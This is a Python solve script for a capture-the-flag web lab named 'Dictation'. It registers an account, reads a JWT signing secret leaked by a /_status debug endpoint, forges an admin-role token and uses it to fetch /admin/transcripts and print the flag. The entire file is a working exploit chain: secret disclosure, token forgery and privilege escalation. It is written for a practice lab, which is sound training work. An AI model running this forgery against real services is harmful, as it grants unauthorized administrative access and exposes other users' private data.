#!/usr/bin/env python3
"""Dictation: debug endpoint leaks the JWT secret -> forge role=admin -> /admin/transcripts.
usage: python3 solve.py <instance-link>      (pip install requests pyjwt)"""
import os, sys
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "common"))
import random
import jwt
import gate, instance


def main():
    if len(sys.argv) != 2:
        sys.exit(__doc__)
    base = instance.web_lab(sys.argv[1])
    print(f"[*] lab: {base}")
    s = gate.session(base)
    print("[+] proof-of-work gate passed")

    email = f"pwn{random.randint(10000, 99999)}@attacker.ctf"
    s.post(f"{base}/auth/register", data={"name": "pwn", "email": email, "password": "pwnpwnpwn"}, timeout=15).raise_for_status()
    claims = jwt.decode(s.cookies.get("krispline_token"), options={"verify_signature": False})
    print(f"[+] registered {email}; own token: {claims}")

    cfg = s.get(f"{base}/_status", timeout=15).json()["config"]
    print(f"[+] GET /_status leaks jwt_secret ({cfg['jwt_algorithm']}): {cfg['jwt_secret']}")

    forged = jwt.encode({"sub": 1, "email": "admin@krispline-notes.ctf", "role": "admin"}, cfg["jwt_secret"], algorithm="HS256")
    for c in list(s.cookies):                      # replace the cookie, never send two
        if c.name == "krispline_token":
            s.cookies.clear(c.domain, c.path, c.name)
    s.cookies.set("krispline_token", forged)
    print("[+] forged an admin token")

    r = s.get(f"{base}/admin/transcripts", timeout=15)
    flag = instance.flag_in(r.text)
    sys.exit(f"[-] no flag ({r.status_code})") if not flag else print(f"[+] flag: {flag}")


if __name__ == "__main__":
    main()
